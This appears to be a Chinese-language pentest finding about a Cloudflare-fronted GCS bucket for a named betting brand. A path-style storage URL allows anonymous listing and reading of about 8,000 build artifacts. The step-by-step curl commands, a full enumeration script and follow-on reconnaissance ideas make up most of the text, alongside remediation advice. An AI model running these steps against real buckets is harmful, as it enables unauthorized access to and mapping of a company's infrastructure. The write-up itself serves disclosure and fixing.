# 域名型 GCS 桶 hl.premierbet.com：CF 前台 403，path-style 匿名列桶 + 直读全量 SPA 构建产物

## 摘要
`hl.<brand>.com` 这类域名型 GCS 桶（bucket 名 = 完整 host）挂在 Cloudflare 后面时，
CF 托管规则对该 host 的**所有路径**统一回 `HTTP/2 403`、`4550B`、`<title>Attention Required! | Cloudflare</title>`。
只看前台会把「CF 在挡」误读成「桶私有/不可访问」。

GCS 另有一个域名不在 CF 规则内的 path-style 入口：
```
https://storage.googleapis.com/<bucket>/<object>
```
请求直达桶 IAM。该桶 ACL 授予了 `allUsers` 的 `storage.objects.list` + `storage.objects.get`，
因此可匿名列全量键、并匿名读取任意对象 —— 本例全文前端构建产物。

与同族条目「域名型 GCS 桶被 CF 403 拦截时用 path-style 直读」（cms-ui-data-dev1/dev2，CMS 数据源）的区别：
那条泄露的是运营配置（banners/menus/payments/promo-codes）；
**本条泄露的是 SPA 构建产物本身**（esm.js / index.html / assets/package.json / project.json / languages / config），
产出物是「内部包名与版本、Nx 工程配置、多品牌与国家映射」，用于离线审计与按国家扩线。

## 入口
```
https://hl.<brand>.com/                                       # 前台（CF，403）
https://storage.googleapis.com/hl.<brand>.com/                 # 绕过入口（匿名 list/get）
https://storage.googleapis.com/hl.<brand>.com/<Key>            # 对象直读
```
桶名来源：
- 域名型桶 = 该静态子域的完整 host；
- 或从现役 SPA 主 bundle / HAR 里的 `storage.googleapis.com/<bucket>`、`<bucket>.storage.googleapis.com` 反查；
- 或从前端 `assets(host)`、`staticHost`、`cdnBase` 一类配置字段取。

## 前置条件
- 零 Cookie / 零 Authorization / 零签名，全程只读 GET。
- 能访问 443；本机有系统代理时一律 `--noproxy '*'`（mitm 会改写/截断 XML，污染判定）。
- 桶 ACL 授予 `allUsers storage.objects.list`（可列）和/或 `storage.objects.get`（可读）。
- 只需一个事实：桶名 = host。

## 步骤

### 0) 前台基线：证明是 CF 拦，不是桶私有
```bash
curl -sk --noproxy '*' -D - -o /dev/null 'https://hl.<brand>.com/'
# HTTP/2 403
# content-length: 4550
# <title>Attention Required! | Cloudflare</title>
```
单看这一发会误判；必须继续走 path-style。

### 1) path-style 一发定性（ListBucket）
```bash
curl -s --noproxy '*' -D - \
  'https://storage.googleapis.com/hl.<brand>.com/?max-keys=200'
```
```xml
HTTP 200   content-length: 84454   content-type: application/xml
<?xml version='1.0' encoding='UTF-8'?>
<ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
  <Name>hl.<brand>.com</Name>
  ...
  <Key>BJ/desktop/1043.3dcc4b3738c801a1.esm.js</Key>
  ...
  <IsTruncated>true</IsTruncated>
</ListBucketResult>
```

### 2) 取国家/构建维度（delimiter=/）
```bash
curl -s --noproxy '*' \
  'https://storage.googleapis.com/hl.<brand>.com/?delimiter=/&max-keys=300' \
  | grep -o '<Prefix>[^<]*'
# <Prefix>BJ/</Prefix> <Prefix>CD/</Prefix> … <Prefix>ZW/</Prefix> <Prefix>landing/</Prefix>
# → 22 个国家码前缀 + landing/；每个国家下再分 desktop/ 与 mobile/ 两套构建
```
键名结构：
```
<国家码>/desktop|mobile/<构建版本号>.<hash>.<name>.js
<国家码>/desktop|mobile/index.html
<国家码>/desktop|mobile/assets/<asset>.<hash>.<ext>
<国家码>/desktop|mobile/{package.json,project.json,languages,config...}
landing/...
```

### 3) 对象级匿名直读
```bash
B=https://storage.googleapis.com/hl.<brand>.com
# 3.1 主 bundle（文件名带构建 hash，必须从 list 结果里取，不能猜）
curl -s --noproxy '*' -D - -o /dev/null "$B/BJ/desktop/1043.3dcc4b3738c801a1.esm.js"
# HTTP/2 200  content-type: text/javascript  content-length: 830
# (self.webpackChunk=self.webpackChunk||[]).push(...)
# 3.2 内部包名与版本
curl -s --noproxy '*' "$B/BJ/desktop/assets/package.json"
# {"name":"@sahara/shared-assets","version":"1.23.5"}
# 3.3 构建入口，确认国家→品牌映射
curl -s --noproxy '*' "$B/BJ/desktop/index.html"
# 200 text/html  <title>Premier Bet Benin</title><base href="/bj/">
# 3.4 Nx 工程配置（工程名、targets、依赖、构建工具链）
curl -s --noproxy '*' "$B/BJ/desktop/project.json"
# 3.5 语言表 / 运行期配置（apiBase、country、group、KMS/infra 项目名一类字段）
curl -s --noproxy '*' "$B/BJ/desktop/languages"
curl -s --noproxy '*' "$B/BJ/desktop/config"
```

### 4) 全量枚举（XML v1 用 marker/NextMarker）
```python
import urllib.request, urllib.parse, re
BASE = 'https://storage.googleapis.com/hl.<brand>.com/'
marker, total = '', 0
while True:
    q = {'max-keys': '1000'}
    if marker: q['marker'] = marker
    req = urllib.request.Request(BASE + '?' + urllib.parse.urlencode(q),
                                 headers={'User-Agent': 'Mozilla/5.0'})
    d = urllib.request.urlopen(req, timeout=30).read().decode('utf-8', 'replace')
    keys = re.findall(r'<Key>([^<]+)</Key>', d)
    total += len(keys)
    print(len(keys), keys[:2])
    m = re.search(r'<NextMarker>([^<]+)</NextMarker>', d)
    if '<IsTruncated>true' not in d or not m:
        break
    marker = urllib.parse.quote(m.group(1), safe='')
print('total', total)   # 本例约 8000 个对象
```

### 5) 阴性对照（必做）
```bash
# 同品牌其它国家/环境同名桶 + 随机子域 → 应为 NoSuchBucket，排除泛解析/"全 200"
for b in newscm newskw newsmw newssn newstz newszm fixtures supportcm test mobile; do
  printf '%-12s ' "$b"
  curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' \
    "https://storage.googleapis.com/$b/?max-keys=1"
done
# 全部 404 <Code>NoSuchBucket</Code> → 只有 hl 桶真实存在且可读
# 不存在的对象键也应 404 <Code>NoSuchKey</Code>
```

## 判据
| 观察 | 判定 |
|---|---|
| 前台 403 + 4550B CF 页，storage.googleapis.com 同桶 200 + `<ListBucketResult>` + 真实 `<NextMarker>` | 匿名 ListBucket 成立 |
| `?delimiter=/` 返回 22 个国家码 CommonPrefixes + `landing/` | 影响面 = 全部国家站构建 |
| 对象 GET 200 且 content-type 为 `text/javascript` / `text/html` / `application/json` | 匿名 GetObject 成立 |
| 同品牌其它桶 404 `NoSuchBucket`；不存在键 404 `NoSuchKey` | 排除泛解析与全 200 假象 |
| `AccessDenied`（list）但已知键 GET 200 | list 关、read 开，改已知键直读 |
| 返回站点 HTML 首页 | 该 host 只是 CDN 回落，不是桶前端 |

## 常见失败原因
1. **只测前台**：CF 的 403 与桶私有无法区分，必须换 path-style 入口再判。
2. **走系统代理**：XML 被改写/截断、体积异常 → 一律 `--noproxy '*'` 复测。
3. **猜对象键**：主 bundle 名带构建 hash（`1043.3dcc4b3738c801a1.esm.js`），必须先 list 再取；
   `assets/package.json`、`index.html`、`project.json` 这类固定名可直接拼。
4. **用了 `?list-type=2`**：该桶走 XML v1 语义，用 `prefix=` / `delimiter=` / `marker=`，翻页看 `NextMarker`。
5. **`?policy`**：会被 GCS 当作列表参数回键列表，**不是**桶策略泄露，别误读。
6. **CF 边缘缓存**：短时间重复翻页可能拿到同一页，换随机 query 或等 10s。

## 影响与后续价值
- 泄露面：22 个国家 × desktop/mobile 的完整 SPA 构建产物（JS chunk、index.html、assets、languages、config），
  约 8000 个对象，匿名可全量下载。
- 内部信息：包名与版本 `@sahara/shared-assets 1.23.5`、Nx 构建配置（`project.json`）、
  集团多品牌 ↔ 国家码映射、`sahara-nonprod` KMS 项目名（非生产基础设施命名）。
- 复用路径：
  1. 按 22 国前缀做表，逐国取 `index.html` / 主 `esm.js`，grep `apiBase` / `apiUrl` / `country` / `group`，
     得到各国家独立 API 基址（多租户/多国家站点通常一套代码、多套后端）；
  2. 下载全部 chunk 做离线审计：路由、隐藏接口、客户端校验、硬编码常量；
  3. `package.json` / `project.json` 定位内部包与构建工程，配合 sourcemap 还原源文件结构。
- 定级 medium：匿名只读，泄露构建产物与内部命名；**本次未测写入**（只读口径），桶内未见密钥/凭据。

## 修复
- 桶 IAM 移除 `allUsers storage.objects.list`；必须公网分发时只给对象级 `get`，或改私有桶 + 签名 URL/CDN 回源。
- 前端产物不放入可列举的桶；构建目录加随机前缀，且不保留 `package.json` / `project.json` / 构建元数据。
- 不要把 CF 的 403 当作安全边界：同一桶的 `storage.googleapis.com` 入口独立于该规则，需在桶侧收紧。